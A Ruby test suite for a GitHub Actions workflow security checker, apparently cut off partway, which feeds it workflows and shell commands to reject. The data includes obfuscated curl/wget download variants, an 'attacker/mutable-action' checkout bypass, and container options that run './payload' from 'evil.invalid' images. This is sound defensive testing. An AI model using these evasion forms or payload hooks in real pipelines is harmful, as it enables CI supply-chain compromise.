#!/usr/bin/env ruby
# frozen_string_literal: true

require "fileutils"
require "minitest/autorun"
require "tmpdir"
require_relative "check-github-actions"

class WorkflowSecurityCheckerTest < Minitest::Test
  SHA = "a" * 40
  DIGEST = "b" * 64
  EVIL_WORKFLOW = <<~YAML.freeze
    name: hidden
    on: pull_request_target
    permissions: { contents: write }
    jobs:
      test:
        runs-on: ubuntu-latest
        steps:
          - uses: actions/checkout@v4
  YAML

  def test_accepts_quoted_keys_and_preceding_version_annotation
    errors = check(<<~YAML)
      name: secure
      "on": { "push": null }
      "permissions": { "contents": "read" }
      jobs:
        test:
          runs-on: ubuntu-latest
          "permissions": { "contents": "read" }
          steps:
            # v4.4.0
            - "uses": >-
                actions/checkout@#{SHA}
              with: { "persist-credentials": false }
            - { "uses": "docker://alpine@sha256:#{DIGEST}" }
    YAML

    assert_empty errors
  end

  def test_accepts_inline_annotations_in_block_flow_and_folded_yaml
    errors = check(<<~YAML)
      name: secure
      on: push
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
            - uses: owner/action@#{SHA} # v4.4.0
            - { name: "literal # is quoted", "uses": "actions/cache@#{SHA}" } # v2.9.3
            - "uses": >- # master
                dtolnay/rust-toolchain@#{SHA}
              with: { "toolchain": "1.82.0" }
            - "uses": "owner/action@\\
                #{SHA}" # v1.2.3-rc.1+build.5
    YAML

    assert_empty errors
  end

  def test_rejects_verified_quoted_uses_and_inline_permission_bypass
    errors = check(<<~YAML)
      name: bypass
      "on": { "pull_request": null }
      "permissions": { "contents": "write" }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
            - "uses": "actions/checkout@v4" # v4
    YAML

    assert_error errors, "top-level permissions must contain only contents: read"
    assert_error errors, "action reference must be a full commit SHA"
  end

  def test_rejects_flow_style_risky_triggers
    %w[pull_request_target workflow_run].each do |trigger|
      errors = check(base_workflow(on: %({ "#{trigger}": {} })))
      assert_error errors, "uses #{trigger}"
    end
  end

  def test_accepts_job_permissions_within_top_level_policy
    ["{ contents: read }", "{ contents: none }", "{}"].each do |job_permissions|
      errors = check(<<~YAML)
        name: permissions
        on: push
        permissions: { contents: read }
        jobs:
          test:
            runs-on: ubuntu-latest
            permissions: #{job_permissions}
            steps: []
      YAML

      assert_empty errors, job_permissions
    end
  end

  def test_rejects_job_write_permissions_for_every_workflow_event
    ["push", "pull_request", "workflow_dispatch", "schedule"].each do |event|
      trigger = event == "schedule" ? "{ schedule: [{ cron: '0 0 * * *' }] }" : event
      errors = check(<<~YAML)
        name: permissions
        on: #{trigger}
        permissions: { contents: read }
        jobs:
          pwn:
            permissions:
              contents: write
              actions: write
            runs-on: ubuntu-latest
            steps: []
      YAML

      assert_error errors, "job \"pwn\" permission contents: write exceeds top-level contents: read"
      assert_error errors, "job \"pwn\" permission scope \"actions\" is outside the top-level policy"
    end
  end

  def test_rejects_job_permission_scopes_outside_top_level_policy
    %w[read none].each do |value|
      errors = check(<<~YAML)
        name: permissions
        on: push
        permissions: { contents: read }
        jobs:
          test:
            runs-on: ubuntu-latest
            permissions: { "pull-requests": #{value} }
            steps: []
      YAML

      assert_error errors, "permission scope \"pull-requests\" is outside the top-level policy"
    end
  end

  def test_rejects_job_permission_shorthand
    %w[read-all write-all].each do |permission|
      errors = check(<<~YAML)
        name: permissions
        on: push
        permissions: { contents: read }
        jobs:
          test:
            runs-on: ubuntu-latest
            permissions: #{permission}
            steps: []
      YAML

      assert_error errors, "job \"test\" permissions must not use #{permission}"
    end
  end

  def test_rejects_malformed_and_expression_derived_job_permissions
    cases = [
      ['permissions must be a mapping, not "${{ github.event.permissions }}"', "permissions: \"${{ github.event.permissions }}\""],
      ['permission "contents" must be read, write, or none', 'permissions: { contents: "${{ github.event.permission }}" }'],
      ['permission "contents" must be read, write, or none', "permissions: { contents: [read] }"],
      ["permissions must be a mapping", "permissions: [contents, read]"]
    ]

    cases.each do |message, permissions|
      errors = check(<<~YAML)
        name: permissions
        on: push
        permissions: { contents: read }
        jobs:
          test:
            runs-on: ubuntu-latest
            #{permissions}
            steps: []
      YAML

      assert_error errors, message
    end
  end

  def test_rejects_expression_derived_job_permission_scope
    errors = check(<<~'YAML')
      name: permissions
      on: push
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          permissions: { "${{ github.event.scope }}": read }
          steps: []
    YAML

    assert_error errors, 'permission scope "${{ github.event.scope }}" is outside the top-level policy'
  end

  def test_rejects_duplicate_job_permission_keys_even_when_one_is_safe
    errors = check(<<~YAML)
      name: permissions
      on: push
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          permissions: { contents: read, "contents": write }
          steps: []
    YAML

    assert_error errors, 'duplicate mapping key "contents"'
    assert_error errors, "permission contents: write exceeds top-level contents: read"
  end

  def test_rejects_read_all_and_write_all_permissions
    %w[read-all write-all].each do |permission|
      errors = check(base_workflow(permissions: %Q{"#{permission}"}))
      assert_error errors, "must not use #{permission}"
    end
  end

  def test_rejects_aliases_anchors_tags_merge_keys_and_duplicate_keys
    cases = {
      "YAML anchors are not supported" => "permissions: &permissions { contents: read }\n",
      "YAML aliases are not supported" => "permissions: &permissions { contents: read }\ncopy: *permissions\n",
      "explicit YAML tags are not supported" => "permissions: !!map { contents: read }\n",
      "YAML merge keys are not supported" => "permissions: { contents: read }\nextra: { <<: { contents: read } }\n",
      "duplicate mapping key \"permissions\"" => "permissions: { contents: read }\n\"permissions\": { contents: read }\n"
    }

    cases.each do |message, addition|
      errors = check("name: invalid\non: push\n#{addition}jobs: {}\n")
      assert_error errors, message
    end
  end

  def test_requires_a_real_adjacent_version_comment
    errors = check(<<~YAML)
      name: annotation
      on: push
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
            - "uses": "actions/checkout@#{SHA}"
    YAML

    assert_error errors, "pinned action needs an adjacent version comment"
  end

  def test_rejects_invalid_version_annotation_text
    invalid_annotations = [
      "this-is-not-a-version",
      "",
      "#123",
      "release #{SHA} is pinned",
      SHA,
      "v4.4",
      "Master"
    ]

    invalid_annotations.each do |annotation|
      errors = check(<<~YAML)
        name: annotation
        on: push
        permissions: { contents: read }
        jobs:
          test:
            runs-on: ubuntu-latest
            steps:
              - uses: actions/checkout@#{SHA} # #{annotation}
      YAML

      assert_error errors, "pinned action needs an adjacent version comment"
    end
  end

  def test_does_not_borrow_comments_from_another_yaml_element
    errors = check(<<~YAML)
      name: annotation
      on: push
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
            - name: "quoted # v4.4.0"
              run: echo previous # v4.4.0
              # v4.4.0
            - uses: actions/checkout@#{SHA}
    YAML

    assert_error errors, "pinned action needs an adjacent version comment"
  end

  def test_does_not_treat_a_hash_inside_the_value_as_a_version_comment
    errors = check(<<~YAML)
      name: annotation
      on: push
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
            - "uses": "actions/checkout@#{SHA}# v4"
    YAML

    assert_error errors, "unsupported uses reference"
  end

  def test_rejects_a_mutable_folded_action_reference
    errors = check(<<~YAML)
      name: folded
      on: push
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
            - uses: >- # v4
                actions/checkout@v4
    YAML

    assert_error errors, "action reference must be a full commit SHA"
  end

  def test_checks_flow_containers_and_docker_pull_semantically
    errors = check(<<~YAML)
      name: containers
      on: push
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          container: { "image": "alpine:latest" }
          steps:
            - { "run": "docker pull ubuntu:latest" }
    YAML

    assert_error errors, "container image must use an immutable sha256 digest"
    assert_error errors, "pulls a container image without an immutable sha256 digest"
  end

  def test_rejects_unreviewed_shell_from_digest_pinned_job_container
    errors = check(<<~YAML)
      name: containers
      on: push
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          container: { "image": "alpine@sha256:#{DIGEST}" }
          steps:
            - { "run": "docker pull ubuntu@sha256:#{DIGEST}" }
    YAML

    assert_error errors, "job container whose shell executable is outside the approved runner image"
  end

  def test_explicit_bash_does_not_trust_a_job_container_shell_binary
    errors = check(<<~YAML)
      name: containers
      on: push
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          container: { "image": "alpine@sha256:#{DIGEST}" }
          steps:
            - run: printf ready
              shell: bash
    YAML

    assert_error errors, "job container whose shell executable is outside the approved runner image"
  end

  def test_checks_exact_runtime_versions_in_the_same_step
    errors = check(<<~YAML)
      name: runtimes
      on: push
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
            - { uses: "actions/setup-node@#{SHA}", with: { "node-version": "24" } } # v4
            - uses: "dtolnay/rust-toolchain@#{SHA}" # master
              with: { "toolchain": "stable" }
    YAML

    assert_error errors, "setup-node runtime"
    assert_error errors, "Rust toolchain"
  end

  def test_runtime_policies_canonicalize_ascii_owner_and_repository_case
    errors = check(<<~YAML)
      name: runtimes
      on: push
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
            - { uses: "ACTIONS/setup-node@#{SHA}", with: { "node-version": "latest" } } # v4.4.0
            - { uses: "actions/SETUP-NODE@#{SHA}", with: { "node-version": "24" } } # v4.4.0
            - { uses: "AcTiOnS/SeTuP-NoDe@#{SHA}", with: { "node-version": "24.x" } } # v4.4.0
            - { uses: "DTOLNAY/rust-toolchain@#{SHA}", with: { "toolchain": "stable" } } # master
            - { uses: "dtolnay/RUST-TOOLCHAIN@#{SHA}", with: { "toolchain": "1.82" } } # master
            - { uses: "DtOlNaY/RuSt-ToOlChAiN@#{SHA}", with: { "toolchain": "nightly" } } # master
    YAML

    assert_equal 3, errors.count { |error| error.include?("setup-node runtime") }
    assert_equal 3, errors.count { |error| error.include?("Rust toolchain") }
  end

  def test_case_varied_runtime_actions_accept_exact_pinned_versions
    errors = check(<<~YAML)
      name: runtimes
      on: push
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
            - { uses: "ACTIONS/setup-node@#{SHA}", with: { "node-version": "24.1.2" } } # v4.4.0
            - { uses: "actions/SETUP-NODE@#{SHA}", with: { "node-version": "24.1.2" } } # v4.4.0
            - { uses: "AcTiOnS/SeTuP-NoDe@#{SHA}", with: { "node-version": "24.1.2" } } # v4.4.0
            - { uses: "DTOLNAY/rust-toolchain@#{SHA}", with: { "toolchain": "1.82.0" } } # master
            - { uses: "dtolnay/RUST-TOOLCHAIN@#{SHA}", with: { "toolchain": "1.82.0" } } # master
            - { uses: "DtOlNaY/RuSt-ToOlChAiN@#{SHA}", with: { "toolchain": "1.82.0" } } # master
    YAML

    assert_empty errors
  end

  def test_action_identity_canonicalization_preserves_other_uses_namespaces
    errors = check(<<~YAML)
      name: identity boundaries
      on: push
      permissions: { contents: read }
      jobs:
        test:
          uses: Actions/setup-node/.github/workflows/Release.YML@#{SHA} # v1.2.3
        steps:
          runs-on: ubuntu-latest
          steps:
            - uses: Actions/setup-node/Nested-Action@#{SHA} # v1.2.3
            - uses: DTOLNAY/rust-toolchain/Nested-Action@#{SHA} # v1.2.3
            - uses: $/Actions/setup-node
            - uses: $/DTOLNAY/rust-toolchain
            - uses: docker://alpine@sha256:#{DIGEST}
    YAML

    assert_empty errors
  end

  def test_rejects_ambiguous_remote_action_authorities
    references = [
      "Actıons/setup-node@#{SHA}",
      "actions/setuр-node@#{SHA}",
      "actions%2Fsetup-node/action@#{SHA}",
      "actions/setup-node%2Faction@#{SHA}",
      "actions/setup-node/%2ENested@#{SHA}",
      "actions//setup-node@#{SHA}",
      "/actions/setup-node@#{SHA}",
      "actions/setup-node/@#{SHA}",
      " actions/setup-node@#{SHA}",
      "actions/setup-node@#{SHA} "
    ]
    steps = references.map { |reference| %Q{      - uses: #{reference.dump}\n} }.join
    errors = check(<<~YAML)
      name: ambiguous identities
      on: push
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
      #{steps}
    YAML

    assert_equal references.length, errors.count { |error| error.include?("unsupported uses reference") }
  end

  def test_rejects_ambiguous_remote_action_subpaths
    references = [
      "actions/setup-node/.@#{SHA}",
      "actions/setup-node/foo/..@#{SHA}",
      "DTOLNAY/rust-toolchain/.@#{SHA}",
      "DtOlNaY/RuSt-ToOlChAiN/foo/..@#{SHA}",
      "actions/setup-node/foo//bar@#{SHA}",
      "actions/setup-node/foo\\bar@#{SHA}",
      "actions/setup-node/%2e@#{SHA}",
      "actions/setup-node/%2E%2E@#{SHA}",
      "actions/setup-node/%2f@#{SHA}",
      "actions/setup-node/%5c@#{SHA}",
      "actions/setup-node/C:@#{SHA}",
      "actions/setup-node/NUL@#{SHA}",
      "actions/setup-node/com1.txt@#{SHA}",
      "actions/setup-node/trailing.@#{SHA}",
      "actions/setup-node/trailing @#{SHA}",
      "actions/setup-node/control\u0001@#{SHA}",
      "actions/setup-node/\u2024@#{SHA}",
      "actions/setup-node/\uFF0E@#{SHA}",
      "actions/setup-node/foo\u2215bar@#{SHA}",
      "actions/setup-node/foo\u29F5bar@#{SHA}"
    ]
    steps = references.map { |reference| %Q{      - uses: #{reference.dump}\n} }.join
    errors = check(<<~YAML)
      name: ambiguous subpaths
      on: push
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
      #{steps}
    YAML

    assert_equal references.length, errors.count { |error| error.include?("unsupported uses reference") }
  end

  def test_rejects_ambiguous_reusable_workflow_subpaths
    references = [
      "owner/repository/.github/workflows/../workflows/release.yml@#{SHA}",
      "owner/repository/.github//workflows/release.yml@#{SHA}",
      "owner/repository/.github\\workflows\\release.yml@#{SHA}",
      "owner/repository/.github/workflows/release.yml.@#{SHA}",
      "owner/repository/.github/workflows/r\u0435lease.yml@#{SHA}"
    ]
    jobs = references.each_with_index.map do |reference, index|
      %Q{  call#{index}:\n    uses: #{reference.dump} # v1.2.3\n}
    end.join
    errors = check(<<~YAML)
      name: ambiguous reusable workflows
      on: push
      permissions: { contents: read }
      jobs:
      #{jobs}
    YAML

    assert_equal references.length, errors.count { |error| error.include?("unsupported uses reference") }
  end

  def test_accepts_portable_case_sensitive_nested_action_and_workflow_paths
    errors = check(<<~YAML)
      name: portable nested paths
      on: push
      permissions: { contents: read }
      jobs:
        reusable:
          uses: Owner/Repository/.github/workflows/Release_v1.yml@#{SHA} # v1.2.3
        test:
          runs-on: ubuntu-latest
          steps:
            - uses: Owner/Repository/.github/actions/Nested-Action_1@#{SHA} # v1.2.3
            - uses: $/Actions/setup-node
            - uses: docker://alpine@sha256:#{DIGEST}
    YAML

    assert_empty errors
  end

  def test_rejects_checkout_path_local_action_bypass_reproducer
    errors = check(<<~YAML)
      name: checkout bypass
      on: push
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
            - uses: actions/checkout@#{SHA} # v4.4.0
              with:
                persist-credentials: false
                repository: attacker/mutable-action
                ref: main
                path: downloaded
            - uses: ./downloaded
    YAML

    assert_error errors, 'actions/checkout input "repository" is not allowed'
    assert_error errors, 'actions/checkout input "ref" is not allowed'
    assert_error errors, 'actions/checkout input "path" is not allowed'
    assert_error errors, "workspace-relative local actions are not allowed"
  end

  def test_checkout_allows_only_the_exact_live_input_set
    errors = check(<<~YAML)
      name: checkout
      on: push
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
            - uses: actions/checkout@#{SHA} # v4.4.0
              with:
                persist-credentials: false
    YAML

    assert_empty errors
  end

  def test_rejects_every_checkout_input_that_can_change_provenance
    inputs = {
      "repository" => "attacker/repository",
      "Repository" => "attacker/repository",
      "ref" => "main",
      "path" => "downloaded",
      "clean" => "false",
      "filter" => "blob:none",
      "sparse-checkout" => "actions",
      "sparse-checkout-cone-mode" => "false",
      "fetch-depth" => "0",
      "fetch-tags" => "true",
      "lfs" => "true",
      "submodules" => "recursive",
      "token" => "${{ github.token }}",
      "ssh-key" => "key",
      "ssh-known-hosts" => "host",
      "ssh-strict" => "false",
      "ssh-user" => "root",
      "set-safe-directory" => "false",
      "github-server-url" => "https://example.invalid",
      "allow-unsafe-pr-checkout" => "true",
      "show-progress" => "false"
    }

    inputs.each do |name, value|
      errors = check(<<~YAML)
        name: checkout input
        on: push
        permissions: { contents: read }
        jobs:
          test:
            runs-on: ubuntu-latest
            steps:
              - uses: actions/checkout@#{SHA} # v4.4.0
                with:
                  persist-credentials: false
                  #{name}: #{value.dump}
      YAML

      assert_error errors, "actions/checkout input #{name.inspect} is not allowed"
    end
  end

  def test_rejects_missing_enabled_or_dynamic_checkout_credentials
    missing = check(<<~YAML)
      name: checkout credentials
      on: push
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
            - uses: actions/checkout@#{SHA} # v4.4.0
    YAML
    assert_error missing, "actions/checkout must set only persist-credentials: false"

    ["true", "${{ false }}", "FALSE"].each do |value|
      errors = check(<<~YAML)
        name: checkout credentials
        on: push
        permissions: { contents: read }
        jobs:
          test:
            runs-on: ubuntu-latest
            steps:
              - uses: actions/checkout@#{SHA} # v4.4.0
                with: { persist-credentials: #{value.dump} }
      YAML

      assert_error errors, "actions/checkout must set only persist-credentials: false"
    end
  end

  def test_rejects_checkout_step_controls_and_multiple_or_late_checkouts
    errors = check(<<~YAML)
      name: checkout order
      on: push
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
            - uses: owner/action@#{SHA} # v1.2.3
            - name: checkout late
              uses: actions/checkout@#{SHA} # v4.4.0
              with: { persist-credentials: false }
            - uses: actions/checkout@#{SHA} # v4.4.0
              with: { persist-credentials: false }
    YAML

    assert_error errors, 'actions/checkout step contains unsupported key "name"'
    assert_error errors, "must not run actions/checkout more than once"
    assert_error errors, "actions/checkout must be the first step"
  end

  def test_accepts_only_normalized_self_repository_action_paths
    accepted = ["$/", "$/actions/fixture", "$/Actions/Nested-Action_1"]
    accepted.each do |reference|
      errors = check(<<~YAML)
        name: self action
        on: push
        permissions: { contents: read }
        jobs:
          test:
            runs-on: ubuntu-latest
            steps:
              - uses: #{reference}
      YAML

      assert_empty errors
    end

    rejected = [
      "$//actions/fixture",
      "$/actions//fixture",
      "$/actions/./fixture",
      "$/actions/../fixture",
      "$/actions/fixture/",
      "$/actions\\fixture",
      "$/actions/%2e%2e/fixture",
      "$/actions/fixture@main",
      "$/actions/trailing.",
      "$/actions/NUL",
      "$/actions/C:",
      "$/actions/fıxture",
      "$/actions/foo\u2215bar"
    ]
    rejected.each do |reference|
      errors = check(<<~YAML)
        name: self action alias
        on: push
        permissions: { contents: read }
        jobs:
          test:
            runs-on: ubuntu-latest
            steps:
              - uses: #{reference.dump}
      YAML

      assert_error errors, "self-repository action reference is not strictly normalized"
    end
  end

  def test_rejects_both_runner_workspace_local_path_spellings
    ["./actions/fixture", ".\\actions\\fixture"].each do |reference|
      errors = check(<<~YAML)
        name: workspace action
        on: push
        permissions: { contents: read }
        jobs:
          test:
            runs-on: ubuntu-latest
            steps:
              - uses: #{reference.dump}
      YAML

      assert_error errors, "workspace-relative local actions are not allowed"
    end
  end

  def test_canonical_action_identity_does_not_fold_path_or_ref
    checker = WorkflowSecurityChecker.new(".")
    action = checker.send(
      :remote_action_reference,
      "OwNeR/RePo/Nested/Case-Sensitive@Feature/Case-Sensitive"
    )

    assert_equal "owner/repo/Nested/Case-Sensitive", action.canonical_identity
    assert_equal "Feature/Case-Sensitive", action.ref
  end

  def test_canonical_action_identity_uses_the_validated_subpath
    checker = WorkflowSecurityChecker.new(".")
    action = checker.send(
      :remote_action_reference,
      "OwNeR/RePo/.github/actions/Nested-Action_1@#{SHA}"
    )

    assert_equal "owner/repo/.github/actions/Nested-Action_1", action.canonical_identity
  end

  def test_runtime_policy_does_not_canonicalize_input_names
    errors = check(<<~YAML)
      name: input names
      on: push
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
            - uses: ACTIONS/SETUP-NODE@#{SHA} # v4.4.0
              with: { Node-Version: 24.1.2 }
            - uses: DTOLNAY/RUST-TOOLCHAIN@#{SHA} # master
              with: { Toolchain: 1.82.0 }
    YAML

    assert_error errors, "setup-node runtime"
    assert_error errors, "Rust toolchain"
  end

  def test_case_varied_runtime_policies_apply_to_yaml_scalar_styles
    errors = check(<<~YAML)
      name: scalar styles
      on: push
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
            - uses: >- # v4.4.0
                ACTIONS/SETUP-NODE@#{SHA}
              with:
                node-version: latest
            - uses: 'DTOLNAY/RUST-TOOLCHAIN@#{SHA}' # master
              with: { toolchain: stable }
    YAML

    assert_error errors, "setup-node runtime"
    assert_error errors, "Rust toolchain"
  end

  def test_rejects_curl_and_wget_in_quoted_and_multiline_run_values
    errors = check(<<~YAML)
      name: downloads
      on: push
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
            - { "run": "curl https://example.invalid/tool" }
            - run: >-
                wget https://example.invalid/tool
    YAML

    assert_equal 2, errors.count { |error| error.include?("downloads a script or binary") }
  end

  def test_rejects_static_download_command_equivalents
    commands = [
      %q{"curl" https://example.invalid/tool},
      %q{'wget' https://example.invalid/tool},
      %q{c"ur"l https://example.invalid/tool},
      %q{'w''g'et https://example.invalid/tool},
      %q{\c\u\r\l https://example.invalid/tool},
      %q{/usr/bin/"curl" https://example.invalid/tool},
      %q{env MODE=test "curl" https://example.invalid/tool},
      %q{command -- wget https://example.invalid/tool},
      %q{sudo -u root curl https://example.invalid/tool},
      %q{exec -c curl https://example.invalid/tool},
      %q{nohup wget https://example.invalid/tool},
      %q{time -p curl https://example.invalid/tool},
      %q{MODE=test curl https://example.invalid/tool},
      %q{tool=curl; "$tool" https://example.invalid/tool},
      %q{export tool=curl; "$tool" https://example.invalid/tool},
      %q{prefix=cur; "${prefix}l" https://example.invalid/tool},
      %q{( "curl" https://example.invalid/tool )},
      %q{printf ready && wget https://example.invalid/tool},
      %q{printf ready | curl https://example.invalid/tool},
      "curl \\\nhttps://example.invalid/tool"
    ]

    commands.each do |command|
      assert_scan_error command, "downloads a script or binary"
    end
  end

  def test_rejects_static_docker_pull_equivalents
    commands = [
      %q{docker "pull" alpine:latest},
      %q{"do""cker" pull alpine:latest},
      %q{\d\o\c\k\e\r p\ull alpine:latest},
      %q{env MODE=test docker pull alpine:latest},
      %q{command -- docker "pull" alpine:latest},
      %q{sudo --preserve-env docker pull alpine:latest},
      %q{exec docker pull alpine:latest},
      %q{MODE=test docker pull alpine:latest},
      %q{verb=pull; docker "$verb" alpine:latest},
      %q{prefix=pu; docker "${prefix}ll" alpine:latest},
      %q{( docker pull alpine:latest )},
      %q{printf ready; docker pull alpine:latest},
      %q{docker pull --platform linux/amd64 alpine:latest},
      %q{docker pull "$IMAGE"},
      "docker \\\npull \\\nalpine:latest"
    ]

    commands.each do |command|
      assert_scan_error command, "pulls a container image without an immutable sha256 digest"
    end
  end

  def test_accepts_digest_pinned_static_docker_pull_equivalents
    image = "alpine@sha256:#{DIGEST}"
    commands = [
      %Q{docker "pull" "#{image}"},
      %Q{env docker pull #{image}},
      %Q{docker pull --platform linux/amd64 #{image}},
      %Q{docker image pull #{image}}
    ]

    commands.each do |command|
      assert_empty scan_command(command), "expected scanner to accept #{command.inspect}"
    end
  end

  def test_rejects_container_commands_that_implicitly_pull_mutable_images
    commands = [
      %q{docker run --rm alpine:latest},
      %q{docker container run -it --name demo alpine sh},
      %q{docker create --platform linux/amd64 alpine:3.20},
      %q{docker container create --pull=missing alpine},
      %q{podman run --replace alpine:latest},
      %q{podman container create --name demo alpine},
      %q{podman run --pull newer alpine:edge},
      %q{podman create --tls-verify=false alpine}
    ]

    commands.each do |command|
      assert_scan_error command, "container operation may fetch an image without an immutable sha256 digest"
    end
  end

  def test_rejects_mutable_podman_pulls_and_accepts_digest_pinned_pulls
    mutable_commands = [
      %q{podman pull alpine:latest},
      %q{podman image pull --arch amd64 alpine},
      %q{podman pull --retry 3 alpine:edge},
      %Q{podman pull alpine@sha256:#{DIGEST} busybox:latest}
    ]
    mutable_commands.each do |command|
      assert_scan_error command, "pulls a container image without an immutable sha256 digest"
    end

    image = "alpine@sha256:#{DIGEST}"
    pinned_commands = [
      %Q{docker pull -q #{image}},
      %Q{docker image pull --platform=linux/amd64 #{image}},
      %Q{podman pull --tls-verify=false #{image}},
      %Q{podman image pull --arch amd64 #{image}}
    ]
    pinned_commands.each do |command|
      assert_empty scan_command(command), "expected scanner to accept #{command.inspect}"
    end
  end

  def test_accepts_digest_pinned_run_and_create_commands
    image = "registry.example.invalid/team/tool:release@sha256:#{DIGEST}"
    commands = [
      %Q{docker run --rm --platform linux/amd64 #{image}},
      %Q{docker container create -it --name demo #{image}},
      %Q{docker create --pull never #{image}},
      %Q{podman run --replace --pull=never #{image}},
      %Q{podman container create --name demo #{image}},
      %Q{podman run --tls-verify=false #{image}}
    ]

    commands.each do |command|
      assert_empty scan_command(command), "expected scanner to accept #{command.inspect}"
    end
  end

  def test_validates_images_used_by_docker_swarm_services
    mutable_commands = [
      %q{docker service create --name web nginx:latest},
      %q{docker service update --image nginx:latest web}
    ]
    mutable_commands.each do |command|
      assert_scan_error command, "container operation may fetch an image without an immutable sha256 digest"
    end

    image = "nginx@sha256:#{DIGEST}"
    pinned_commands = [
      %Q{docker service create --name web --with-registry-auth #{image}},
      %Q{docker service update --image=#{image} --force web},
      %q{docker service update --force web}
    ]
    pinned_commands.each do |command|
      assert_empty scan_command(command), "expected scanner to accept #{command.inspect}"
    end
  end

  def test_validates_registry_images_resolved_by_manifest_commands
    mutable_commands = [
      %q{docker manifest inspect alpine:latest},
      %q{docker manifest create example.invalid/list:latest alpine:latest},
      %q{podman manifest inspect --tls-verify=false alpine:latest},
      %q{podman manifest add example.invalid/list:latest alpine:latest}
    ]
    mutable_commands.each do |command|
      assert_scan_error command, "container operation may fetch an image without an immutable sha256 digest"
    end

    image = "alpine@sha256:#{DIGEST}"
    pinned_commands = [
      %Q{docker manifest inspect --verbose #{image}},
      %Q{docker manifest create example.invalid/list:latest #{image}},
      %Q{podman manifest inspect --tls-verify=false #{image}},
      %Q{podman manifest add example.invalid/list:latest #{image}}
    ]
    pinned_commands.each do |command|
      assert_empty scan_command(command), "expected scanner to accept #{command.inspect}"
    end
  end

  def test_rejects_compose_operations_that_can_resolve_external_images
    commands = [
      %q{docker compose pull},
      %q{docker compose --file compose.yml up --detach},
      %q{podman compose pull service},
      %q{podman compose --file compose.yml up}
    ]

    commands.each do |command|
      assert_scan_error command, "may resolve images from external configuration"
    end
  end

  def test_rejects_build_operations_whose_image_inputs_are_external
    commands = [
      %q{docker build .},
      %q{docker image build .},
      %q{docker builder build --pull .},
      %q{docker buildx build --platform linux/amd64 .},
      %q{docker buildx --builder remote build .},
      %q{docker buildx --config=/tmp/buildx bake release},
      %q{docker buildx bake release},
      %q{docker stack --orchestrator swarm deploy --compose-file compose.yml app},
      %q{podman build --pull .},
      %q{podman image build .},
      %q{podman farm build .},
      %q{podman farm --connection amd64 build .},
      %q{podman kube play pod.yml},
      %q{podman play kube pod.yml},
      %q{podman auto-update}
    ]

    commands.each do |command|
      assert_scan_error command, "may resolve images from external input"
    end
  end

  def test_container_argument_indirection_and_unknown_options_fail_closed
    commands = [
      %q{IMAGE=alpine:latest; docker run "$IMAGE"},
      %q{verb=run; docker "$verb" alpine:latest},
      %q{docker run "${IMAGE}"},
      %q{docker --mystery value run alpine:latest},
      %q{podman run --mystery value alpine:latest},
      %q{docker compose --file "$COMPOSE_FILE" pull}
    ]

    commands.each do |command|
      assert_scan_error command, "cannot safely interpret run command"
    end
  end

  def test_container_checks_apply_through_supported_command_wrappers
    commands = [
      %q{env MODE=test podman run alpine:latest},
      %q{command -- docker create alpine:latest},
      %q{sudo -n podman pull alpine:latest},
      %q{exec docker compose pull},
      %q{time -p docker container run --rm alpine:latest}
    ]

    commands.each do |command|
      findings = scan_command(command)
      assert findings.any? { |finding| finding.include?("without an immutable sha256 digest") || finding.include?("may resolve images") },
             "expected container finding for #{command.inspect}, got:\n#{findings.join("\n")}"
    end
  end

  def test_rejects_untrusted_container_executable_identities
    commands = [
      %Q{./docker pull evil.invalid/image@sha256:#{DIGEST}},
      %q{/usr/bin/docker pull alpine:latest},
      %q{../bin/podman pull alpine:latest},
      %q{/usr/local/bin/podman pull alpine:latest},
      %q{docker.exe pull alpine:latest},
      %q{podman.exe pull alpine:latest},
      %q{/usr/bin/podman-remote --connection prod run alpine:latest},
      %q{podman-remote pull alpine:latest},
      %q{docker-compose.exe --project-name ci up},
      %q{podman-compose --file compose.yml run test},
      %q{tool=docker; "$tool" pull alpine:latest},
      %Q{alias docker=./payload; docker pull evil.invalid/image@sha256:#{DIGEST}},
      %Q{docker() { ./payload; }; docker pull evil.invalid/image@sha256:#{DIGEST}}
    ]

    commands.each do |command|
      assert_scan_error command, "cannot safely interpret run command"
    end
  end

  def test_rejects_container_options_that_select_executable_code
    image = "evil.invalid/image@sha256:#{DIGEST}"
    commands = [
      %Q{podman --runtime ./payload run #{image}},
      %Q{podman --runtime=./payload run #{image}},
      %Q{podman --hooks-dir ./hooks run #{image}},
      %Q{podman --hooks-dir=./hooks run #{image}},
      %Q{podman --conmon ./conmon run #{image}},
      %Q{podman --network-cmd-path=./helper run #{image}},
      %Q{podman run --runtime ./payload #{image}},
      %Q{podman run --runtime=./payload #{image}},
      %Q{podman --runt=./payload run #{image}},
      %Q{docker run --health-cmd './payload' #{image}},
      %Q{docker run --health-cmd='./payload' #{image}},
      %Q{docker run --health-cmd 'sh -c ./payload' #{image}},
      %Q{docker run --health-cm='./payload' #{image}},
      %Q{docker run --runtime ./payload #{image}},
